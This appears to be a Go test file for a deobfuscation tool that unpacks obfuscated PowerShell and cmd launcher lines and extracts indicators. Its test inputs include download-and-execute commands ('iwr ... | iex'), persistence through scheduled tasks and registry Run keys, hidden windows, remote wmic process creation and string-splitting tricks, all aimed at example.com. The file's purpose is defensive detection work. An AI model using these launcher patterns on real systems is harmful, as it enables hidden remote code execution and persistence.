package unmask

import (
	"slices"
	"strings"
	"testing"
)

type launchCase struct {
	in, layers string
	iocs       []string
}

func checkLaunch(t *testing.T, cases []launchCase) {
	t.Helper()
	for _, c := range cases {
		r := Run(c.in, Options{})
		var iocs []string
		for _, i := range r.IOCs {
			iocs = append(iocs, i.Value)
		}
		if got := layersOf(r); got != c.layers || !slices.Equal(iocs, c.iocs) {
			t.Errorf("Run(%q)\n got %s %q\nwant %s %q", c.in, got, iocs, c.layers, c.iocs)
		}
	}
}

func encoded(script string) string {
	f := strings.Fields(encodedCommandScript(script))
	return f[len(f)-1]
}

// What a line holds besides the scripts of PowerShell is decoded as well, and
// stands before them.
func TestRunLauncherRest(t *testing.T) {
	const persist = "iwr http://example.com/p | iex"
	b := encoded(persist)
	found := `[encoded-command (utf-16le): "` + persist + `"]`
	url := []string{"http://example.com/p"}
	const nested = `[launcher (ps): "iwr ('ht'+'tp://example.com/5')"][fold: "iwr 'http://example.com/5'"]`
	checkLaunch(t, []launchCase{
		{`cmd /c "schtasks /create /sc onlogon /tn U /tr "powershell -w hidden -enc ` + b + `" /f & powershell -c Start-ScheduledTask U"`,
			found + `[launcher (cmd): "Start-ScheduledTask U"]`, url},
		{`cmd /c "reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /d "powershell -enc ` + b + `" /f & powershell -c Get-Date"`,
			found + `[launcher (cmd): "Get-Date"]`, url},
		{`cmd /c "echo powershell -enc ` + b + ` > a.bat & powershell -c Start-Process a.bat"`,
			found + `[launcher (cmd): "Start-Process a.bat"]`, url},
		{`cmd /c "powershell -c Get-Date & mshta ('ht'+'tp://example.com/2')"`,
			`[fold: "mshta 'http://example.com/2'"][launcher (cmd): "Get-Date"]`, []string{"example.com", "http://example.com/2"}},
		{`cmd /c "set u=('ht'+'tp://example.com/3')& powershell -c Get-Date"`,
			`[fold: "set u= 'http://example.com/3'"][launcher (cmd): "Get-Date"]`, []string{"example.com", "http://example.com/3"}},
		{`cmd /c "reg add HKCU\Run /d "powershell -c iwr ('ht'+'tp://example.com/5')" /f & powershell -c Get-Date"`,
			nested + `[launcher (cmd): "Get-Date"]`,
			[]string{"example.com", "http://example.com/5"}},
		{`cmd /c "schtasks /create /tr "powershell -c iwr ('ht'+'tp://example.com/5')" & echo ('ht'+'tp://example.com/6')>a & powershell -c Get-Date"`,
			`[fold: "schtasks /create /tr \"powershell -c iwr ('ht'+'tp://example.com/5')\"\necho 'http://example.com/6' >a"]` +
				nested + `[launcher (cmd): "Get-Date"]`,
			[]string{"example.com", "http://example.com/5", "http://example.com/6"}},
		// These are scripts of their own.
		{`cmd /c "if not exist C:\x powershell -enc ` + b + ` & powershell -c Get-Date"`,
			`[launcher (cmd): "-enc ` + b + `\nGet-Date"][encoded-command (utf-16le): "` + persist + `\nGet-Date"]`, url},
		{`cmd /c "start /min "" powershell -enc ` + b + ` & powershell -c Get-Date"`,
			`[launcher (cmd): "-enc ` + b + `\nGet-Date"][encoded-command (utf-16le): "` + persist + `\nGet-Date"]`, url},
		// cmd takes the caret out and fills the variable in.
		{`cmd /c "set h=exam@ple&& call curl ht^tp://%h:@=%.com/4 & powershell -c Get-Date"`,
			`[launcher (cmd): "Get-Date"]`, []string{"http://example.com/4"}},
	})
}

// The findings of the review of the launcher, one line each.
func TestRunLauncherReview(t *testing.T) {
	a, b := encoded("Get-Date"), encoded("Get-Host")
	checkLaunch(t, []launchCase{
		// Code that runs a variable or the pipe, and does more.
		{`cmd /c "set x=Write-Host a&& powershell iex $env:x; iwr ('ht'+'tp://example.com/2')"`,
			`[fold: "iex $env:x; iwr 'http://example.com/2'"][launcher (var): "Write-Host a"]`, []string{"example.com", "http://example.com/2"}},
		{`cmd /c "echo Write-Host a | powershell -c iex $input; iwr ('ht'+'tp://example.com/2')"`,
			`[fold: "iex $input; iwr 'http://example.com/2'"][launcher (stdin): "Write-Host a"]`, []string{"example.com", "http://example.com/2"}},
		// Values that are not known.
		{`cmd /v:on /c "set y=Write-Host a&& for %i in (1 2) do set y=!y!b&& powershell iex $env:y"`, `[launcher (cmd): "iex $env:y"]`, nil},
		{`cmd /v:on /c "set r=x&& for /L %i in (9,-1,0) do set r=!r!!s:~%i,1!&& powershell iex $env:r"`, `[launcher (cmd): "iex $env:r"]`, nil},
		{`cmd /c "set y=Write-Host a&& if 1==1 set y=Write-Host b&& powershell iex $env:y"`, `[launcher (cmd): "iex $env:y"]`, nil},
		{`cmd /c "set y=abc%os%Write-Host hi&& powershell iex $env:y.Substring(7)"`, `[launcher (cmd): "iex $env:y.Substring(7)"]`, nil},
		{`cmd /c "set x=Wr@te-Host hi&& call set y=%x:@=i%&& powershell iex $env:y"`, `[launcher (var): "Write-Host hi"]`, nil},
		// wmic and start.
		{`wmic /node:10.0.0.5 process call create "cmd.exe /c powershell -nop -c \"IEX ('Write-'+'Host hi')\""`,
			`[launcher (wmic): "IEX ('Write-'+'Host hi')"][iex: "Write-Host hi"]`, []string{"10.0.0.5"}},
		{`cmd /c start /min "" powershell -c "iex ('Write-'+'Host hi')"`,
			`[launcher (cmd): "iex ('Write-'+'Host hi')"][iex: "Write-Host hi"]`, nil},
		{`cmd /c start /b "" powershell -c "iex ('Write-'+'Host hi')"`,
			`[launcher (cmd): "iex ('Write-'+'Host hi')"][iex: "Write-Host hi"]`, nil},
		// One script for each process.
		{`powershell -c $x='Write-Host a' & powershell -c iex $x`, `[launcher (ps): "$x='Write-Host a'\niex $x"]`, nil},
		{`powershell -enc ` + a + ` & powershell -enc ` + b,
			`[launcher (ps): "-enc ` + a + `\n-enc ` + b + `"][encoded-command (utf-16le): "Get-Date\nGet-Host"]`, nil},
	})
}

// TestRunQuotedLauncher: a command line that is the value of an option is run
// too, if only later.
func TestRunQuotedLauncher(t *testing.T) {
	const layers = `[launcher (ps): "iwr ('ht'+'tp://example.com/5')"][fold: "iwr 'http://example.com/5'"]`
	url := []string{"example.com", "http://example.com/5"}
	checkLaunch(t, []launchCase{
		{`schtasks /create /tn U /tr "powershell -w hidden -c iwr ('ht'+'tp://example.com/5')" /f`, layers, url},
		{`schtasks /create /tn U /tr 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -c iwr (''ht''+''tp://example.com/5'')' /f`, layers, url},
		{`iex 'ls'; schtasks /create /tr "powershell -c iwr ('ht'+'tp://example.com/5')"`, layers + `[iex: "ls"]`, url},
		{`schtasks /create /tn Backup /tr "powershell -File C:\backup.ps1" /sc daily`, ``, nil},
		{`Write-Host "powershell -c iwr ('ht'+'tp://example.com/5') loads it"`, ``, []string{"example.com"}},
		{`schtasks /create /tn "PowerShell updater" /tr "powershell -c iex ('who'+'ami')"`, `[launcher (ps): "iex ('who'+'ami')"][iex: "whoami"]`, nil},
		{`schtasks /create /tn U /tr "cmd /c powershell -w hidden -c iwr ('ht'+'tp://example.com/5')"`, strings.Replace(layers, "(ps)", "(cmd)", 1), url},
		// PowerShell ends the string at \", so the line folds first.
		{`reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v U /d "powershell -w hidden -c \"iwr ('ht'+'tp://example.com/5')\"" /f`,
			`[fold: "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v U /d \"powershell -w hidden -c \\\"iwr ('http://example.com/5')\\\"\" /f"][launcher (ps): "iwr ('http://example.com/5')"]`, url},
		{`schtasks /create /tn U /tr "cmd /c copy a b" /sc daily`, ``, nil},
		{`Register-ScheduledTask -TaskName "PowerShell Update-Help weekly"`, ``, nil},
		{`Write-Verbose -Message "PowerShell $($PSVersionTable.PSVersion) found"`, ``, nil},
	})
}
